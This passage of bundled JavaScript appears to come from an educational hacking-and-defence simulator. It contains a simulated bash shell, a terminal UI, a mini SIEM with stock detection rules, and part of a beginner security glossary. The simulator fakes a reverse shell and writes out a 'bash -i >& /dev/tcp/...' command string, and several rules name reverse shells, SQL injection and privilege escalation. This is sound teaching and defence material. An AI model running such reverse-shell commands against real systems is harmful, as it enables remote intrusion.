        for (const p of parts) {
          let t2 = p.t;
          if (p.q) quoted = true;
          if (p.q !== "s") {
            if (!p.q && !s2 && (t2 === "~" || t2.startsWith("~/"))) t2 = this.f.u.home + t2.slice(1);
            for (let m2; m2 = t2.match(/\$\(([^()]*(?:\([^()]*\))?[^()]*)\)|`([^`]+)`/); ) {
              const r = await this.sub(m2[1] ?? m2[2], io);
              const v = r.replace(/\n+$/, "").replace(/\$/g, "");
              t2 = t2.slice(0, m2.index) + v + t2.slice(m2.index + m2[0].length);
              if (!p.q) split = true;
            }
            t2 = t2.replace(/\$(\?|\$|\w+|\{\w+\})/g, (_, n) => {
              n = n.replace(/[{}]/g, "");
              return n === "?" ? this.last : n === "$" ? 4242 : this.f.env[n] ?? "";
            }).replace(/\u0001/g, "$");
            if (!p.q && /[*?]/.test(t2)) glob = true;
          }
          s2 += t2;
        }
        if (split && !quoted) {
          out.push(...s2.split(/\s+/).filter(Boolean));
          continue;
        }
        if (glob) {
          const g = this.glob(s2);
          if (g.length) {
            out.push(...g);
            continue;
          }
        }
        if (s2 || quoted) out.push(s2);
      }
      return out;
    }
    async sub(cmd, io) {
      let o = "";
      await this.exec(cmd, { ...io, out: (s2) => o += s2, nested: true });
      return strip(o);
    }
    glob(pat) {
      const abs = this.path(pat), segs = abs.split("/").filter(Boolean);
      let cur = ["/"];
      for (const s2 of segs) {
        const re = new RegExp("^" + s2.replace(/[.+^${}()|[\]\\]/g, "\\$&").replace(/\*/g, ".*").replace(/\?/g, ".") + "$");
        cur = cur.flatMap((d) => /[*?]/.test(s2) ? this.f.h.fs.list(d).filter((n) => re.test(n) && (s2[0] === "." || n[0] !== ".")).map((n) => (d === "/" ? "" : d) + "/" + n) : this.f.h.fs.get((d === "/" ? "" : d) + "/" + s2) ? [(d === "/" ? "" : d) + "/" + s2] : []);
      }
      if (pat.startsWith("/")) return cur;
      const base = this.f.cwd === "/" ? "/" : this.f.cwd + "/";
      return cur.map((p) => p.startsWith(base) ? p.slice(base.length) : p);
    }
    async exec(line, io) {
      const top = !io.nested && !this.quiet;
      const at = this.f;
      let cap = "";
      const o = { ...io, out: (s2) => {
        s2 = String(s2);
        if (cap.length < 6e4) cap += s2;
        io.out(s2);
      } };
      try {
        if (!this.checkAlive(o.out)) return this.last;
        const rs = line.match(/\/dev\/tcp\/([\w.]+)\/(\d+)/);
        if (rs && /bash|sh/.test(line)) {
          this.last = await this.reverse(rs[1], +rs[2], o);
          return this.last;
        }
        for (const { pipe, join } of parse(line)) {
          if (join === "&&" && this.last !== 0 || join === "||" && this.last === 0) continue;
          this.last = await this.pipe(pipe, 0, null, o);
        }
      } catch (e) {
        if (e.name === "AbortError") {
          o.out("^C\n");
          this.last = 130;
        } else if (e instanceof ShErr) {
          o.out(`bash: ${e.message}
`);
          this.last = e.code;
        } else {
          o.out(`bash: internal error: ${e.message}
`);
          console.error(e);
          this.last = 1;
        }
      }
      if (top && line.trim()) this.w.emit("cmd", { line: line.trim(), host: at.h.name, user: at.u.name, out: strip(cap), code: this.last, cwd: this.f.cwd, now: { host: this.f.h.name, user: this.f.u.name } });
      return this.last;
    }
    async pipe(cmds, i, stdin, io) {
      const cmd = cmds[i], last = i === cmds.length - 1;
      const words = await this.expand(cmd.words, io);
      let outTo = null, app = false, errNull = false, errOut = false;
      for (const r of cmd.redir) {
        if (r.op === "2>&1") {
          errOut = true;
          continue;
        }
        if (r.op === ">&2") continue;
        const [f] = await this.expand([r.w], io);
        if (r.op === "<") {
          const p = this.path(f);
          this.need(p, "r", f);
          stdin = this.f.h.fs.read(p);
        } else if (r.op.startsWith("2")) errNull = true;
        else {
          if (r.op === "&>" || r.op === ">&") errOut = true;
          outTo = f;
          app = r.op === ">>";
        }
      }
      if (outTo && outTo !== "/dev/null") {
        const p = this.path(outTo);
        if (!this.f.h.fs.canCreate(this.f.u, p)) throw new ShErr(`${outTo}: ${this.f.h.fs.get(norm(p + "/..")) ? "Permission denied" : "No such file or directory"}`);
        if (this.f.h.fs.get(p)?.type === "d") throw new ShErr(`${outTo}: Is a directory`);
      }
      let buf = "", chain = Promise.resolve(), streamed = false;
      const live = !last && !outTo && ["tail", "tcpdump", "ping", "journalctl"].includes(basename(words[0] || "")) && words.some((x) => /^-\w*f$/.test(x) || /tcpdump|ping/.test(x));
      const fhost = this.f.h;
      const out = (s2) => {
        s2 = String(s2);
        if (outTo) buf += strip(s2);
        else if (last) io.out(s2);
        else if (live) {
          streamed = true;
          chain = chain.then(() => this.pipe(cmds, i + 1, s2, io));
        } else buf += s2;
      };
      const err = (s2) => {
        if (errNull) return;
        if (errOut) out(s2);
        else io.out(s2);
      };
      let code;
      try {
        code = await this.call(words, { stdin, out, err, io, tty: last && !outTo });
      } finally {
        if (outTo && outTo !== "/dev/null") {
          const p = this.path(outTo);
          if (app && fhost.fs.get(p)) fhost.fs.append(p, buf);
          else fhost.fs.put(p, buf, fhost.fs.get(p) ? {} : { owner: this.f.u.name });
          this.w.emit("fs", { host: fhost.name, path: p });
          buf = "";
        }
      }
      await chain;
      return last || streamed ? code : this.pipe(cmds, i + 1, strip(buf), io);
    }
    need(p, m2, shown) {
      const fs = this.f.h.fs, n = fs.get(p);
      if (!n) {
        if (!fs.can(this.f.u, norm(p + "/.."), "x") && fs.get(norm(p + "/.."))) throw new ShErr(`${shown}: Permission denied`);
        throw new ShErr(`${shown}: No such file or directory`);
      }
      if (!fs.can(this.f.u, p, m2)) throw new ShErr(`${shown}: Permission denied`);
      return n;
    }
    /* run an already-expanded argv. asUser lets sudo and SUID programs change identity. */
    async call(words, x, asUser) {
      if (!words.length) return 0;
      let [name, ...args] = words;
      const asg = name.match(/^(\w+)=(.*)$/s);
      if (asg) {
        this.f.env[asg[1]] = asg[2];
        return words.length > 1 ? this.call(args, x, asUser) : 0;
      }
      const f = this.f, h2 = f.h;
      let u = asUser || f.u;
      const cmdName = basename(name);
      let def2 = COMMANDS[cmdName];
      if (!def2?.builtin) {
        let p = name.includes("/") ? this.path(name) : ["/usr/local/bin/", "/usr/bin/", "/bin/"].map((d) => d + name).find((q) => h2.fs.get(q));
        let node = p && h2.fs.get(p);
        if (node && p === "/usr/bin/bash") node = h2.fs.get("/bin/bash");
        if (!node) {
          x.err(name.includes("/") ? `bash: ${name}: No such file or directory
` : `bash: ${name}: command not found
`);
          return 127;
        }
        if (node.type === "d") {
          x.err(`bash: ${name}: Is a directory
`);
          return 126;
        }
        if (!h2.fs.can(u, p, "x")) {
          x.err(`bash: ${name}: Permission denied
`);
          return 126;
        }
        const bin = node.content.match(/^\x7fELF (\S+)/);
        if (!bin) return this.script(node.content, args, x, u);
        def2 = COMMANDS[bin[1]] || null;
        if (!def2) {
          x.out(`${cmdName}: (simulated program, no output)
`);
          return 0;
        }
        if (node.mode & 2048 && node.owner === "root") u = Object.assign(Object.create(u), { suid: h2.users.root });
      }
      const ctx = {
        ...x,
        sh: this,
        w: this.w,
        h: h2,
        fs: h2.fs,
        u,
        args,
        name: cmdName,
        signal: x.io.signal,
        tty: x.tty,
        sleep: (ms) => this.w.sleep(ms, x.io.signal),
        prompt: (t2, hidden) => x.io.prompt ? x.io.prompt(t2, hidden) : null,
        path: (p) => norm(p, f.cwd, f.u.home),
        read: (p) => {
          const q = norm(p, f.cwd, f.u.home), n = h2.fs.get(q);
          if (!n) throw new ShErr(`${cmdName}: ${p}: ${h2.fs.can(u, norm(q + "/.."), "x") || !h2.fs.get(norm(q + "/..")) ? "No such file or directory" : "Permission denied"}`);
          if (n.type === "d") throw new ShErr(`${cmdName}: ${p}: Is a directory`);
          if (!h2.fs.can(u, q, "r")) throw new ShErr(`${cmdName}: ${p}: Permission denied`);
          return n.content;
        },
        write: (p, s2, o) => {
          const q = norm(p, f.cwd, f.u.home);
          if (h2.fs.get(q)?.type === "d") throw new ShErr(`${cmdName}: ${p}: Is a directory`);
          if (!h2.fs.canCreate(u, q)) throw new ShErr(`${cmdName}: ${p}: ${h2.fs.get(norm(q + "/..")) ? "Permission denied" : "No such file or directory"}`);
          h2.fs.put(q, s2, h2.fs.get(q) ? {} : { owner: u.name, group: u.name, ...o });
          this.w.emit("fs", { host: h2.name, path: q });
        },
        root: () => {
          if (u.uid !== 0) throw new ShErr(`${cmdName}: Permission denied (you must be root; try sudo)`);
        },
        call: (a, as) => this.call(a, x, as || u),
        input: (files) => files.length ? files.map((p) => ctx.read(p)).join("") : x.stdin ?? ""
      };
      try {
        return await def2.run(ctx) || 0;
      } catch (e) {
        if (e instanceof ShErr) {
          x.err(e.message + "\n");
          return e.code;
        }
        throw e;
      }
    }
    async script(text, args, x, u) {
      const save = this.f.u;
      let code = 0;
      this.frames.push({ ...this.f, u, env: { ...this.f.env, ...Object.fromEntries(args.map((a, i) => [i + 1, a])) } });
      const depth = this.frames.length;
      try {
        for (const l of text.split("\n")) if (l.trim() && !l.startsWith("#")) {
          code = await this.exec(l, { ...x.io, out: x.out, nested: true });
          if (this.frames.length !== depth) return code;
        }
      } finally {
        if (this.frames.length === depth) this.frames.pop();
      }
      void save;
      return code;
    }
    async reverse(ip, port, io) {
      const dst = this.w.resolve(ip, this.f.h), l = this.w.listeners.get(`${dst}:${port}`);
      const srcIp = this.f.h.ips.find((i) => this.w.routable(i, dst));
      if (!l || l.http || !srcIp) {
        io.out(`bash: connect: Connection refused
`);
        return 1;
      }
      this.w.pkt({ src: srcIp, dst, proto: "TCP", sport: 40822, dport: port, info: `40822 \u2192 ${port} [SYN]`, data: "" });
      const p = this.f.h.proc(this.f.u.name, `bash -i >& /dev/tcp/${ip}/${port} 0>&1`);
      this.f.h.conns.push({ pid: p.pid, local: `${srcIp}:40822`, peer: `${dst}:${port}`, prog: "bash" });
      this.w.log(this.f.h, "proc", `audit: EXECVE ppid=nginx uid=${this.f.u.uid} a0="bash" a1="-i" dest=${dst}:${port}`, { type: "revshell", sev: "high", user: this.f.u.name, ip: dst });
      l.accept({ h: this.f.h, user: this.f.u.name, cwd: this.f.cwd, src: srcIp, pid: p.pid });
      this.w.emit("revshell", { host: this.f.h.name, user: this.f.u.name });
      return 0;
    }
    complete(line) {
      const m2 = line.match(/(\S*)$/), word = m2[1], first = !line.slice(0, m2.index).trim() || /[|;&]\s*$/.test(line.slice(0, m2.index)) || /\bsudo\s+$/.test(line.slice(0, m2.index));
      let opts2;
      if (first && !word.includes("/")) opts2 = [...Object.keys(COMMANDS).filter((k) => COMMANDS[k].builtin), ...this.f.h.fs.list("/usr/bin")].filter((k) => k.startsWith(word)).map((k) => k + " ");
      else {
        const k = word.lastIndexOf("/"), dir = k >= 0 ? word.slice(0, k + 1) : "", part = word.slice(k + 1), d = this.path(dir || ".");
        if (!this.f.h.fs.can(this.f.u, d, "r")) return { word, opts: [] };
        opts2 = this.f.h.fs.list(d).filter((n) => n.startsWith(part) && (part || n[0] !== ".")).map((n) => dir + n + (this.f.h.fs.get((d === "/" ? "" : d) + "/" + n)?.type === "d" ? "/" : " "));
      }
      return { word, opts: [...new Set(opts2)] };
    }
  };

  // src/ui/term.js
  var Terminal = class {
    constructor(session2, entry, { onEdit, banner } = {}) {
      this.session = session2;
      this.w = session2.w;
      this.onEdit = onEdit;
      this.sh = new Shell(this.w, this.w.hosts[entry.host], entry.user, {});
      this.hist = [];
      this.hi = 0;
      this.busy = false;
      this.abort = null;
      this.queue = [];
      this.pendingPrompt = null;
      this.autoAnswers = [];
      this.out = h("div", { class: "term-out" });
      this.input = h("input", { class: "term-in", spellcheck: "false", autocapitalize: "off", autocomplete: "off" });
      this.promptEl = h("span", { class: "prompt" });
      this.inrow = h("div", { class: "term-inrow" }, this.promptEl, this.input);
      this.root = h("div", { class: "term", tabindex: "0" }, this.out, this.inrow);
      this.io = {
        out: (s2) => this.write(s2),
        clear: () => {
          this.out.innerHTML = "";
        },
        edit: (ctx) => this.onEdit?.(ctx),
        prompt: (text, hidden) => new Promise((res) => {
          if (this.autoAnswers.length) {
            const v = this.autoAnswers.shift();
            this.write(`<span class="s">${text}</span>${hidden ? "" : v}
`);
            return res(v);
          }
          this.pendingPrompt = { res, hidden };
          this.promptEl.innerHTML = `<span class="s">${text}</span>`;
          this.input.type = hidden ? "password" : "text";
          this.input.value = "";
          this.focus();
        }),
        get signal() {
          return void 0;
        }
      };
      this.root.addEventListener("mousedown", (e) => {
        if (!getSelection().toString() && e.target.tagName !== "INPUT") setTimeout(() => this.focus(), 0);
      });
      this.input.addEventListener("keydown", (e) => this.key(e));
      if (banner) this.write(banner);
      this.setPrompt();
    }
    focus() {
      this.input.focus();
    }
    write(s2) {
      const node = h("span", { class: "term-line", html: ansi(s2) });
      this.out.append(node);
      this.out.scrollTop = this.out.scrollHeight;
    }
    setPrompt() {
      if (this.pendingPrompt || this.busy) return;
      const p = this.sh.ps1;
      this.promptEl.innerHTML = `<span class="br">[ </span><span class="u">${p.user}</span><span class="at">@</span><span class="h">${p.host}</span><span class="d"> ${p.dir}</span><span class="br"> ]${p.root ? "#" : "$"}&nbsp;</span>`;
      this.input.type = "text";
    }
    async key(e) {
      if (this.pendingPrompt) {
        if (e.key === "Enter") {
          const { res } = this.pendingPrompt;
          this.pendingPrompt = null;
          const v = this.input.value;
          if (!this.io.hidden) this.write(v + "\n");
          this.input.value = "";
          this.input.type = "text";
          res(v);
        } else if (e.key === "c" && e.ctrlKey) {
          const { res } = this.pendingPrompt;
          this.pendingPrompt = null;
          this.input.value = "";
          this.input.type = "text";
          this.write("^C\n");
          res(null);
        }
        return;
      }
      if (e.key === "Enter") {
        e.preventDefault();
        const line = this.input.value;
        this.input.value = "";
        await this.submit(line);
      } else if (e.key === "Tab") {
        e.preventDefault();
        this.tab();
      } else if (e.key === "ArrowUp") {
        e.preventDefault();
        if (this.hi > 0) this.input.value = this.hist[--this.hi] || "";
      } else if (e.key === "ArrowDown") {
        e.preventDefault();
        if (this.hi < this.hist.length) this.input.value = this.hist[++this.hi] || "";
      } else if (e.key === "c" && e.ctrlKey) {
        if (this.busy && this.abort) {
          this.abort.abort();
        } else {
          this.write(this.rendered() + "^C\n");
          this.input.value = "";
        }
      } else if (e.key === "l" && e.ctrlKey) {
        e.preventDefault();
        this.out.innerHTML = "";
      }
    }
    rendered() {
      const p = this.sh.ps1;
      return `\x1B[95m[ \x1B[0m\x1B[95m${p.user}\x1B[0m@\x1B[32m${p.host}\x1B[0m\x1B[33m ${p.dir}\x1B[0m\x1B[95m ]${p.root ? "#" : "$"} \x1B[0m`;
    }
    tab() {
      const { word, opts: opts2 } = this.sh.complete(this.input.value);
      if (opts2.length === 1) this.input.value = this.input.value.slice(0, this.input.value.length - word.length) + opts2[0];
      else if (opts2.length > 1) {
        const common = opts2.reduce((a, b) => {
          let i = 0;
          while (i < a.length && a[i] === b[i]) i++;
          return a.slice(0, i);
        });
        if (common.length > word.length) this.input.value = this.input.value.slice(0, this.input.value.length - word.length) + common;
        this.write(this.rendered() + this.input.value + "\n" + opts2.map((o) => o.trim()).join("   ") + "\n");
      }
    }
    async submit(line) {
      this.write(this.promptEl.textContent ? this.rendered() + line + "\n" : line + "\n");
      if (line.trim()) {
        this.hist.push(line);
        this.sh.hist.push(line);
      }
      this.hi = this.hist.length;
      if (this.busy) {
        this.queue.push(line);
        return;
      }
      this.busy = true;
      this.inrow.style.opacity = ".5";
      this.input.disabled = true;
      this.input.blur();
      this.abort = new AbortController();
      const io = { ...this.io, signal: this.abort.signal };
      try {
        await this.sh.exec(line, io);
      } catch (err) {
        this.write(`\x1B[31m${err.message}\x1B[0m
`);
      }
      this.busy = false;
      this.abort = null;
      this.inrow.style.opacity = "1";
      this.input.disabled = false;
      this.setPrompt();
      this.focus();
      if (this.queue.length) {
        const next = this.queue.shift();
        await this.submit(next);
      }
    }
    runCanned(line, answers) {
      if (answers) this.autoAnswers.push(...answers);
      this.input.value = "";
      return this.submit(line);
    }
    dispose() {
    }
  };

  // src/engine/siem.js
  function parseQuery(q) {
    const [left, right] = q.split("|").map((s2) => s2.trim());
    const terms = [];
    for (const m2 of (left || "").matchAll(/(-?)(?:(\w+):)?(?:"([^"]*)"|(\S+))/g)) terms.push({ not: !!m2[1], f: m2[2], v: (m2[3] ?? m2[4]).toLowerCase() });
    let agg = null;
    if (right) {
      const m2 = right.match(/^count(?:\s+by\s+(\w+))?\s*(?:(>=|>)\s*(\d+))?(?:\s+in\s+(\d+)\s*(s|m)?)?$/i);
      if (!m2) throw new Error("After | write for example: count by ip > 5 in 60s");
      agg = { by: m2[1]?.toLowerCase() || null, n: m2[3] ? +m2[3] + (m2[2] === ">=" ? 0 : 1) : 1, win: m2[4] ? +m2[4] * (m2[5] === "m" ? 60 : 1) * 1e3 : Infinity };
    }
    return { terms, agg };
  }
  var field = (e, f) => {
    if (f === "src") f = "ip";
    if (f === "severity") f = "sev";
    return e[f];
  };
  var match = (e, terms) => terms.every((t2) => {
    let ok;
    if (t2.f && ["source", "src", "ip", "user", "host", "type", "sev", "severity", "status", "ua", "path", "method"].includes(t2.f)) {
      const v = String(field(e, t2.f) ?? "").toLowerCase();
      ok = t2.v.includes("*") ? new RegExp("^" + t2.v.replace(/[.+?^${}()|[\]\\]/g, "\\$&").replace(/\*/g, ".*") + "$").test(v) : v === t2.v;
    } else {
      const s2 = (t2.f ? t2.f + ":" : "") + t2.v;
      let m2 = e.msg.toLowerCase();
      ok = m2.includes(s2);
      if (!ok && m2.includes("%")) {
        try {
          ok = decodeURIComponent(m2.replace(/\+/g, " ")).includes(s2);
        } catch {
        }
      }
    }
    return ok !== t2.not;
  });
  function runQuery(q, events) {
    const { terms, agg } = parseQuery(q);
    const hits = events.filter((e) => match(e, terms));
    if (!agg) return { hits, groups: null, alerts: hits.length ? [{ key: "", events: hits }] : [] };
    const G = /* @__PURE__ */ new Map();
    for (const e of hits) {
      const k = agg.by ? String(field(e, agg.by) ?? "-") : "all";
      if (!G.has(k)) G.set(k, []);
      G.get(k).push(e);
    }
    const alerts = [];
    for (const [k, L] of G) {
      for (let i = 0, j = 0; i < L.length; i++) {
        while (L[i].t - L[j].t > agg.win) j++;
        if (i - j + 1 >= agg.n) {
          alerts.push({ key: k, events: L.slice(j, i + 1) });
          break;
        }
      }
    }
    return { hits, groups: [...G].map(([k, v]) => [k, v.length]).sort((a, b) => b[1] - a[1]), alerts };
  }
  var Detector = class {
    constructor(w) {
      this.w = w;
      this.last = {};
      this.off = w.on((e) => {
        if (e.type === "log") this.check(e.ev);
      });
    }
    check(ev) {
      for (const r of this.w.rules) {
        if (!r.on) continue;
        let p;
        try {
          p = r.p ??= parseQuery(r.q);
        } catch {
          continue;
        }
        if (!match(ev, p.terms)) continue;
        const a = p.agg, key = a?.by ? String(field(ev, a.by) ?? "-") : ev.host;
        if (a && a.n > 1) {
          const since = a.win === Infinity ? 0 : Date.now() - a.win;
          let n = 0;
          for (let i = this.w.events.length - 1; i >= 0 && n < a.n; i--) {
            const e = this.w.events[i];
            if (e.t < since) break;
            if (match(e, p.terms) && (!a.by || String(field(e, a.by) ?? "-") === key)) n++;
          }
          if (n < a.n) continue;
        }
        const id = r.name + "|" + key;
        if (Date.now() - (this.last[id] || 0) < 45e3) continue;
        this.last[id] = Date.now();
        const al = { id: this.w.alerts.length + 1, t: Date.now(), rule: r.name, sev: r.sev || "med", ip: ev.ip, host: ev.host, user: ev.user, msg: ev.msg, tip: r.tip };
        this.w.alerts.push(al);
        this.w.emit("alert", { alert: al });
      }
    }
  };
  var STOCK_RULES = [
    { name: "Many failed SSH logins", q: "type:ssh_fail | count by ip > 5 in 60s", sev: "high", tip: "Someone is guessing passwords. Block the address, then remove the weakness they are guessing at." },
    { name: "Port scan", q: "type:scan", sev: "low", tip: "Someone is mapping the host. Note the address and watch what it does next." },
    { name: "Web path guessing", q: "source:web status:404 | count by ip > 12 in 60s", sev: "med", tip: "A tool is looking for hidden pages." },
    { name: "SQL injection attempt", q: 'source:web "union select"', sev: "high", tip: "Database text inside a web address. Check whether the server answered 200." },
    { name: "Command run by the web server", q: "type:webcmd", sev: "crit", tip: "The website started a shell command. Treat the host as compromised." },
    { name: "Reverse shell", q: "type:revshell", sev: "crit", tip: "A shell on this host is connected to an outside machine. Find it with ss -tnp and kill it." },
    { name: "Privilege escalation", q: "type:privesc", sev: "crit", tip: "A normal user became root." },
    { name: "Login after failures", q: "type:ssh_ok ip:203.0.113.*", sev: "crit", tip: "An outside address logged in. Close the session and change that password." },
    { name: "New user created", q: "type:useradd", sev: "high", tip: "Attackers add accounts to get back in later." },
    { name: "Files renamed in bulk", q: "type:encrypt | count by host > 2 in 60s", sev: "crit", tip: "Looks like ransomware. Cut the source off the network first." }
  ].map((r) => ({ on: true, ...r }));

  // src/glossary/terms.js
  var CATEGORIES = ["Commands", "Basics", "Networking", "Web", "Attack", "Defense", "Crypto"];
  var TERMS = [];
  var t = (id, cat, title, text, x = {}) => TERMS.push({ id, cat, title, text, names: x.names || [title], why: x.why, see: x.see || [] });
  t("terminal", "Basics", "Terminal", "A window where you control the computer by typing commands instead of clicking.", { names: ["terminal", "terminals", "command line"], see: ["shell", "prompt"] });
  t("shell", "Basics", "Shell", "The program inside the terminal that reads what you type and runs it.", { names: ["shell", "shells"], why: `To an attacker, "getting a shell" means being able to run commands on someone else's machine.`, see: ["terminal", "cmd:bash", "reverse-shell"] });
  t("prompt", "Basics", "Prompt", "The text in front of your cursor. It shows who you are, which machine you are on and which folder you are in. It ends in $ for a normal user and # for root.", { names: ["prompt"], see: ["shell", "root"] });
  t("path", "Basics", "Path", "The address of a file, such as /var/log/auth.log. A path that starts with / is counted from the top of the system. Any other path is counted from the folder you are in.", { names: ["file path", "file paths", "absolute path", "relative path"], see: ["cmd:cd", "cmd:pwd"] });
  t("home-folder", "Basics", "Home folder", "The folder where a user keeps their own files. The sign ~ is short for it.", { names: ["home folder", "home folders", "home directory"], see: ["cmd:cd", "hidden-file"] });
  t("hidden-file", "Basics", "Hidden file", "A file whose name starts with a dot. Listings leave it out unless you ask with ls -a. That keeps things tidy; it does not protect anything.", { names: ["hidden file", "hidden files", "dotfile", "dotfiles"], see: ["cmd:ls"] });
  t("flag", "Basics", "Flag", "A secret text such as FLAG{...} hidden in a challenge. Finding it proves you got in. Hand it in with submit.", { names: ["flag", "flags", "FLAG{...}"], see: ["ctf", "cmd:submit"] });
  t("ctf", "Basics", "CTF (capture the flag)", "A hacking game where you solve security puzzles to collect flags. It is a legal way to practise.", { names: ["CTF", "capture the flag"], see: ["flag"] });
  t("root", "Basics", "Root", "The all-powerful user on a Linux system. Root can read, change and delete everything.", { names: ["root"], why: "Attackers try to become root, and defenders limit who can.", see: ["cmd:sudo", "privilege-escalation", "uid"] });
  t("uid", "Basics", "UID (user number)", "The number Linux uses to identify a user. Number 0 is root, whatever name is attached to it.", { names: ["UID", "uid=0", "uid 0", "user id"], why: "A new account with UID 0 is a second root account in disguise.", see: ["root", "cmd:id"] });
  t("account", "Basics", "Account", "An identity on a system, with its own name, files and rights.", { names: ["account", "accounts", "user account"], see: ["uid", "group", "service-account"] });
  t("service-account", "Basics", "Service account", "An account made for a program instead of a person, such as www-data for a web server.", { names: ["service account", "service accounts", "www-data"], why: "It should have only the rights that program needs, so that a break-in stays small.", see: ["least-privilege", "account"] });
  t("group", "Basics", "Group", "A set of users who share the same rights to certain files or commands.", { names: ["user group", "user groups", "sudo group"], see: ["permissions", "cmd:id"] });
  t("permissions", "Basics", "File permissions", "Rules that say who may read, write or run a file. They are set separately for the owner, the group and everyone else.", { names: ["permissions", "permission", "file permissions", "world-readable", "world-writable"], why: "A private file that everyone can read is one of the most common mistakes attackers look for.", see: ["cmd:chmod", "cmd:chown", "suid"] });
  t("suid", "Basics", "SUID", "A special permission that makes a program run with the rights of its owner instead of the person who started it.", { names: ["SUID", "setuid", "SUID bit"], why: "If the owner is root and the program can be tricked, anyone can become root.", see: ["permissions", "privilege-escalation", "cmd:find"] });
  t("process", "Basics", "Process", "A program that is running right now.", { names: ["process", "processes"], see: ["pid", "cmd:ps"] });
  t("pid", "Basics", "PID (process number)", "The number the system gives each running program. You use it to stop one with kill.", { names: ["PID", "process id", "process number"], see: ["process", "cmd:kill"] });
  t("service", "Basics", "Service", "A program that runs in the background and waits to be used, such as a web server or SSH.", { names: ["service", "services", "daemon"], why: "Each service that is reachable is one more door to guard.", see: ["port", "cmd:systemctl", "attack-surface"] });
  t("config-file", "Basics", "Config file", "A text file that holds the settings of a program. Changes usually take effect only after the program restarts.", { names: ["config file", "config files", "configuration file", "settings file"], see: ["cmd:nano", "cmd:sed", "cmd:systemctl"] });
  t("log", "Basics", "Log", "A diary that a program writes about itself: who connected, what they asked for and what went wrong.", { names: ["logs", "log file", "log files", "web server log", "auth.log", "access.log"], why: "Logs are how defenders find out what an attacker did.", see: ["siem", "cmd:grep", "cmd:journalctl"] });
  t("pipe", "Basics", "Pipe ( | )", "The | sign sends the output of one command straight into the next. Small tools joined this way answer big questions.", { names: ["pipe", "pipes"], see: ["cmd:grep", "cmd:sort", "redirect-output"] });
  t("redirect-output", "Basics", "Redirecting output ( > )", "The > sign saves the output of a command to a file and replaces what was there. Two signs, >>, add to the end instead. 2>/dev/null throws error messages away.", { names: ["2>/dev/null", "/dev/null"], see: ["pipe", "cmd:tee"] });
  t("regex", "Basics", "Regular expression", 'A pattern that describes text, such as "a line starting with Failed". Tools like grep and sed use them to search.', { names: ["regex", "regular expression", "regular expressions"], see: ["cmd:grep", "cmd:sed"] });
  t("script", "Basics", "Script", "A text file full of commands that run one after another, so you do not have to type them.", { names: ["script", "scripts", "shell script"], see: ["cmd:bash", "cron"] });
  t("cron", "Basics", "Cron job", "A command that the system runs by itself on a schedule, such as a nightly backup.", { names: ["cron", "cron job", "cron jobs", "scheduled job", "scheduled jobs"], why: "If a root job runs a file that others can change, whoever changes it controls root.", see: ["cmd:crontab", "persistence"] });
  t("environment-variable", "Basics", "Environment variable", "A named value that programs can read, such as HOME for your home folder.", { names: ["environment variable", "environment variables"], see: ["cmd:env", "path-variable"] });
  t("path-variable", "Basics", "PATH", "The list of folders the shell searches when you type a command name.", { names: ["PATH"], see: ["environment-variable", "cmd:which"] });
  t("kernel", "Basics", "Kernel", "The core of the operating system. It controls the hardware and decides what every program may do.", { names: ["kernel"], see: ["cmd:uname"] });
  t("etc-passwd", "Basics", "/etc/passwd", "The list of accounts on a Linux system. Despite the name it holds no passwords today, and every user can read it.", { names: ["/etc/passwd"], see: ["etc-shadow", "account"] });
  t("etc-shadow", "Basics", "/etc/shadow", "The file where Linux keeps password hashes. Only root should be able to read it.", { names: ["/etc/shadow"], see: ["hash", "cracking", "etc-passwd"] });
  t("sudoers", "Basics", "Sudoers", "The rules that say who may run which commands as root. NOPASSWD in a rule means no password is asked for.", { names: ["sudoers", "/etc/sudoers", "NOPASSWD"], see: ["cmd:sudo", "least-privilege"] });
  t("host", "Basics", "Host", "Any machine on a network: a laptop, a server or a phone.", { names: ["host", "hosts", "live host", "live hosts"], see: ["server", "ip-address"] });
  t("server", "Basics", "Server", "A computer, or a program on it, that answers requests from others. The one asking is called the client.", { names: ["server", "servers", "web server", "file server"], see: ["service", "port"] });
  t("database", "Basics", "Database", "A program that stores information in tables and answers questions about it. MySQL is a common one.", { names: ["database", "databases", "MySQL"], see: ["sql", "sql-injection"] });
  t("hexadecimal", "Basics", "Hexadecimal", "A way of writing numbers with sixteen digits, 0 to 9 and a to f. Hashes and MAC addresses are written this way.", { names: ["hexadecimal", "hex"], see: ["cmd:xxd", "hash"] });
  t("network", "Networking", "Network", "A group of machines that can send data to each other.", { names: ["network", "networks"], see: ["lan", "subnet", "router"] });
  t("ip-address", "Networking", "IP address", "The number that identifies a machine on a network, such as 10.10.10.20. Data is delivered to it much like post to a street address.", { names: ["IP", "IPs", "IP address", "IP addresses", "IPv4"], why: "Logs record IP addresses, so they are often the first clue about who did something. They can change or be shared, so they are not proof of a person.", see: ["subnet", "private-ip", "dns"] });
  t("ipv6", "Networking", "IPv6", "The newer kind of IP address, such as 2001:db8::1. It exists because the older kind, IPv4, ran out of numbers.", { names: ["IPv6"], see: ["ip-address"] });
  t("private-ip", "Networking", "Private address", "An IP address that works only inside a local network: 10.x.x.x, 172.16.x.x to 172.31.x.x and 192.168.x.x. The internet does not carry traffic to them.", { names: ["private address", "private addresses", "private IP", "private IPs", "private range"], see: ["nat", "ip-address"] });
  t("public-ip", "Networking", "Public address", "An IP address that can be reached from anywhere on the internet.", { names: ["public address", "public addresses", "public IP", "public IPs"], see: ["private-ip", "nat"] });
  t("subnet", "Networking", "Subnet", "A slice of a network whose addresses belong together. Machines in the same subnet talk directly. To reach another one they go through a router.", { names: ["subnet", "subnets", "subnetting"], see: ["cidr", "router", "segmentation"] });
  t("cidr", "Networking", "CIDR (the /24)", "A short way to write a range of addresses. The number after the slash says how many of the 32 bits are fixed. So 10.10.10.0/24 covers 10.10.10.0 to 10.10.10.255, and a smaller number means a bigger range.", { names: ["CIDR", "address range", "CIDR notation", "10.10.10.0/24", "10.10.20.0/24", "/24", "/16", "/25", "/26", "/27", "/28", "/30"], see: ["subnet", "netmask"] });
  t("netmask", "Networking", "Subnet mask", "Another way to write the size of a subnet. 255.255.255.0 means the same as /24.", { names: ["subnet mask", "netmask", "255.255.255.0"], see: ["cidr", "subnet"] });
  t("broadcast", "Networking", "Broadcast", "A message to every machine in the local network at once. The last address of a subnet is reserved for it.", { names: ["broadcast", "broadcast address"], see: ["subnet", "arp"] });
  t("port", "Networking", "Port", "A numbered door on a machine, from 1 to 65535. Each service listens at its own: web pages at 80 and 443, SSH at 22.", { names: ["port", "ports", "port number"], why: "Every open port is a way in, so close the ones you do not need.", see: ["service", "port-scan", "firewall"] });
